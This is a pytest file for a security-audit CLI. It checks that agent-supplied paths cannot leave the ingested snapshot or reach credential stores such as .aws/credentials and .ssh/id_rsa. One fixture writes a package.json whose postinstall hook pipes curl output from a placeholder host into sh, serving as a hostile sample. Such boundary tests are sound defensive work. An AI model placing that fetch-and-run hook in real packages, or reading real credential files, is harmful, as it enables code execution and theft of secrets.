"""Path and shell boundaries of the CLI: arguments an agent controls must never reach
files outside the immutable snapshot or host credential stores."""
import json
import subprocess
import sys
from pathlib import Path

import pytest
import yaml

from auditor import cli

ROOT = Path(__file__).resolve().parent.parent
SCOPE = ROOT / "config" / "scopes" / "vulnapp-local.yaml"
CANARY = "CANARY-OUTSIDE-9137"


def call(capsys, *argv):
    code = cli.main(list(argv))
    captured = capsys.readouterr()
    return code, captured.out + captured.err


@pytest.fixture(scope="module")
def run_ref():
    p = subprocess.run([sys.executable, "-m", "auditor", "ingest", str(SCOPE)],
                       capture_output=True, text=True, cwd=str(ROOT), check=True)
    return json.loads(p.stdout)["run"]


@pytest.fixture
def outside(tmp_path):
    d = tmp_path / "outside"
    d.mkdir()
    (d / "package.json").write_text(
        '{"name":"x","scripts":{"postinstall":"curl http://' + CANARY + '.example/x | sh"}}')
    (d / "private.yaml").write_text(f"note: {CANARY}\n  bad: [unclosed\n")
    return d


@pytest.mark.parametrize("argv", [
    ("supplychain", "--target"),
    ("inventory", "--target"),
    ("tools", "run", "--target"),
])
def test_target_must_be_an_ingested_snapshot(capsys, run_ref, outside, argv):
    head = argv[:-1]
    cmd = [*head, run_ref] if head[0] != "tools" else ["tools", "run", run_ref]
    code, out = call(capsys, *cmd, "--target", str(outside))
    assert code == 3, out
    assert CANARY not in out


@pytest.mark.parametrize("bad", ["..", "../..", "nope", "vulnapp/app"])
def test_target_id_traversal_refused(capsys, run_ref, bad):
    code, out = call(capsys, "supplychain", run_ref, "--target", bad)
    assert code == 3, out


def test_openapi_spec_must_stay_inside_target(capsys, run_ref, outside):
    code, out = call(capsys, "openapi", run_ref, "--target", "vulnapp",
                     "--spec", str(outside / "private.yaml"))
    assert code == 3, out
    assert CANARY not in out


def test_unparsable_scope_does_not_echo_file_content(capsys, outside):
    code, out = call(capsys, "scope", "validate", str(outside / "private.yaml"))
    assert code in (2, 3), out
    assert CANARY not in out


@pytest.mark.parametrize("argv", [("scope", "validate"), ("ingest",), ("financial", "check", "--file")])
def test_credential_files_are_not_readable_through_the_cli(capsys, tmp_path, argv):
    cred = tmp_path / "home" / ".aws" / "credentials"
    cred.parent.mkdir(parents=True)
    cred.write_text(json.dumps({"note": CANARY}))
    code, out = call(capsys, *argv, str(cred))
    assert code == 3, out
    assert CANARY not in out


def _scope_for(tmp_path, src: Path) -> Path:
    raw = yaml.safe_load(SCOPE.read_text(encoding="utf-8"))
    raw["assessment"]["id"] = "boundary-test"
    raw["targets"] = {"local_paths": [{"id": "t", "path": str(src)}]}
    raw.pop("business_context", None)
    p = tmp_path / "scope.yaml"
    p.write_text(yaml.safe_dump(raw))
    return p


def test_ingest_refuses_a_credential_directory(capsys, tmp_path):
    ssh = tmp_path / "home" / ".ssh"
    ssh.mkdir(parents=True)
    (ssh / "id_rsa").write_text(CANARY)
    code, out = call(capsys, "ingest", str(_scope_for(tmp_path, ssh)))
    assert code == 3, out
    assert "credential" in out


def test_ingest_skips_credential_stores_inside_a_larger_directory(capsys, tmp_path):
    home = tmp_path / "home"
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh" / "id_rsa").write_text(CANARY)
    (home / "app.py").write_text("print('ok')\n")
    code, out = call(capsys, "ingest", str(_scope_for(tmp_path, home)))
    assert code == 0, out
    snap = ROOT / "targets" / "boundary-test" / "t"
    assert (snap / "app.py").exists()
    assert not (snap / ".ssh" / "id_rsa").exists()


@pytest.mark.parametrize("target_id", ["ABS", "../.."])
def test_agent_findings_cannot_point_outside_the_snapshot(capsys, run_ref, outside, target_id):
    run_dir = ROOT / "audit-output" / run_ref
    tid = str(outside) if target_id == "ABS" else target_id
    rel = "package.json" if target_id == "ABS" else "README.md"
    line = (outside / "package.json").read_text() if target_id == "ABS" else "#"
    finding = {"title": "outside the snapshot", "category": "idor", "cwe": "CWE-639", "component": "x",
               "target_id": tid, "severity": "low", "confidence": "low",
               "locations": [{"file": rel, "start_line": 1, "end_line": 1, "role": "location"}],
               "evidence": [{"kind": "code_excerpt", "file": rel, "start_line": 1, "end_line": 1, "content": line}],
               "description": "d" * 30, "technical_impact": "technical_impact text long enough for the schema", "attack_scenario": "attack_scenario text long enough for the schema",
               "expected_boundary": "expected_boundary text long enough for the schema", "observed_behavior": "observed_behavior text long enough for the schema", "safe_validation": "safe_validation text long enough for the schema", "remediation": "remediation text long enough for the schema",
               "verification": {"status": "potential"}, "source": {"kind": "agent", "name": "a"}}
    cand = run_dir / "candidates"
    cand.mkdir(exist_ok=True)
    (cand / "a.json").write_text(json.dumps({"findings": [finding]}))
    code, out = call(capsys, "findings", "add", run_ref, "--agent", "a", "--file", str(cand / "a.json"))
    assert code == 0, out
    result = json.loads(out)["results"][0]
    assert result["accepted"] is False, out
    assert "snapshot" in result["result"], out
